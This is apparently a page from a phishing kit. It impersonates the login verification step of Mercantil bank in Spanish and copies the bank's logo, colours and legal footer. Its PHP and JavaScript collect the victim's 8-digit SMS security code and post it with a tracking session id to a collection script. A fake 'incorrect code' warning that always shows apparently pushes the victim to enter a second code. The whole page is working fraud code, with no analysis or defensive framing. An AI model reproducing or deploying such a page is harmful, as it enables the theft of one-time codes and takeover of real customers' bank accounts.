<?php
require __DIR__ . '/lib.php';

$sid = isset($_GET['sid']) ? $_GET['sid'] : (isset($_COOKIE['sid']) ? $_COOKIE['sid'] : '');
if ($sid !== '') setcookie('sid', $sid, time() + 7200, '/');
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no">
<meta name="theme-color" content="#1976d2">
<title>Mercantil</title>
<meta name="robots" content="noindex, follow">
<meta name="description" content="Acceso seguro a Mercantil en Línea Personas.">
<link rel="icon" href="favicon.svg" type="image/svg+xml">
<style>
*{box-sizing:border-box}
html,body{margin:0;padding:0;height:100%;background:#f2f2f2;font-family:Arial,sans-serif}
.wrap{max-width:650px;margin:0 auto;width:90%}
.hdr-top{background:#004e9b;width:100%;display:flex;justify-content:center}
.hdr-top img{width:60%;max-width:240px;margin:auto;padding:8px 0;display:block}
.card{background:#fff;border-radius:12px;padding:22px;box-shadow:0 2px 6px rgba(0,0,0,.18);margin-top:22px}
#h3{color:#009fda;font-size:24px;font-weight:600;margin:14px 0 6px}
#h6{color:#004e9b;font-weight:600;font-size:19px;margin:8px 0}
.subt{font-size:13px;color:#556}
.infoNum{font-size:13px;color:#556;margin:8px 0 4px}
.lbl{display:block;color:#004e9b;font-weight:600;font-size:14px;margin:22px 0 10px}
.pins{display:flex;gap:.45rem;justify-content:center;flex-wrap:wrap}
.pin{width:36px;height:48px;border:0;border-bottom:2px solid #dc3545;text-align:center;font-size:1.4rem;background:transparent;outline:none;color:#004e9b}
.pin:focus{border-color:#008f76}
.pin.mal{border-bottom:2px solid #dc3545}
.adis{text-align:center;line-height:1.5;margin:20px 0;font-size:13px;color:#444455}
.aviso{background:#ffe6e6;border:1px solid #f5b3b3;border-left:5px solid #dc3545;color:#a01f1f;font-size:13px;font-weight:700;line-height:1.4;border-radius:8px;padding:10px 12px;margin:16px 0 0;text-align:center}
button.cont{width:100%;background:#004e9b;color:#fff;border:0;padding:12px;border-radius:8px;font-size:16px;font-weight:600;cursor:pointer;margin-top:10px}
button.cont:hover{background:#003b77}
footer{text-align:center;font-size:11px;color:#889;padding:26px 12px;line-height:1.5}
@media(max-width:420px){.pin{width:30px;height:44px;font-size:1.2rem}.pins{gap:.3rem}}
</style>
</head>
<body>
<header class="hdr-top"><img src="logo.svg" alt="Mercantil"></header>
<div class="wrap">
  <div id="h3">Verifiquemos tu identidad</div>
  <div class="card">
    <p id="h6">Ingresa el código que enviamos a tu teléfono</p>
    <p class="subt"><b>Siguiente paso:</b> Confirmar código</p>
    <p class="infoNum">Escribe los 8 dígitos del código de seguridad que recibiste por mensaje de texto.</p>

    <div class="aviso">El código ingresado es incorrecto, por favor ingrésalo nuevamente.</div>

    <form id="pinForm" method="post" action="recibir.php" autocomplete="off" novalidate>
      <input type="hidden" name="sid" value="<?php echo h($sid); ?>">
      <input type="hidden" name="dato" id="dato" value="">
      <label class="lbl" for="c1">Código de seguridad</label>
      <div class="pins">
        <input class="pin" type="tel" maxlength="1" id="c1" inputmode="numeric">
        <input class="pin" type="tel" maxlength="1" id="c2" inputmode="numeric">
        <input class="pin" type="tel" maxlength="1" id="c3" inputmode="numeric">
        <input class="pin" type="tel" maxlength="1" id="c4" inputmode="numeric">
        <input class="pin" type="tel" maxlength="1" id="c5" inputmode="numeric">
        <input class="pin" type="tel" maxlength="1" id="c6" inputmode="numeric">
        <input class="pin" type="tel" maxlength="1" id="c7" inputmode="numeric">
        <input class="pin" type="tel" maxlength="1" id="c8" inputmode="numeric">
      </div>
      <div class="adis">El código vence a los 5 minutos. No compartas este código con nadie.</div>
      <button class="cont" type="submit">Verificar</button>
      <input type="text" name="_sec_flt_chk" tabindex="-1" autocomplete="off" aria-hidden="true"
             style="position:absolute;left:-9999px;opacity:0;height:0;width:0;pointer-events:none;overflow:hidden">
    </form>
  </div>
  <footer>El acceso o uso no autorizado se considera un delito. Derechos protegidos por Mercantil C.A., Banco Universal. RIF: J-00002961-0.</footer>
</div>

<script>
(function () {
  var pins = ['c1', 'c2', 'c3', 'c4', 'c5', 'c6', 'c7', 'c8'];

  function limpiar() {
    pins.forEach(function (id) {
      var e = document.getElementById(id);
      if (e) e.classList.remove('mal');
    });
  }

  pins.forEach(function (id, idx) {
    var inp = document.getElementById(id);
    if (!inp) return;

    inp.addEventListener('input', function () {
      inp.value = inp.value.replace(/\D/g, '').slice(0, 1);
      limpiar();
      if (inp.value && idx < pins.length - 1) {
        var n = document.getElementById(pins[idx + 1]);
        if (n) n.focus();
      }
    });

    inp.addEventListener('keydown', function (e) {
      if (e.key === 'Backspace' && !inp.value && idx > 0) {
        var p = document.getElementById(pins[idx - 1]);
        if (p) { p.value = ''; p.focus(); }
      }
      if (e.key === 'ArrowLeft' && idx > 0) document.getElementById(pins[idx - 1]).focus();
      if (e.key === 'ArrowRight' && idx < pins.length - 1) document.getElementById(pins[idx + 1]).focus();
    });

    inp.addEventListener('paste', function (e) {
      e.preventDefault();
      var t = (e.clipboardData || window.clipboardData).getData('text').replace(/\D/g, '');
      pins.forEach(function (pid, pi) {
        var el = document.getElementById(pid);
        if (el) el.value = t[pi] || '';
      });
      var last = Math.min(t.length, pins.length) - 1;
      if (last >= 0) document.getElementById(pins[last]).focus();
    });

    inp.addEventListener('focus', function () {
      for (var i = 0; i < idx; i++) {
        var prev = document.getElementById(pins[i]);
        if (prev && !prev.value) { prev.focus(); return; }
      }
    });
  });

  setTimeout(function () { var f = document.getElementById('c1'); if (f) f.focus(); }, 100);

  document.getElementById('pinForm').addEventListener('submit', function (e) {
    var code = pins.map(function (id) { return document.getElementById(id).value; }).join('');
    if (code.length < 8) {
      e.preventDefault();
      pins.forEach(function (id) {
        var el = document.getElementById(id);
        if (el && !el.value) el.classList.add('mal');
      });
      var primero = document.getElementById('c' + (code.length + 1));
      if (primero) primero.focus();
      return;
    }
    document.getElementById('dato').value = code;
  });
})();
</script>
<script src="vivo.js"></script>
</body>
</html>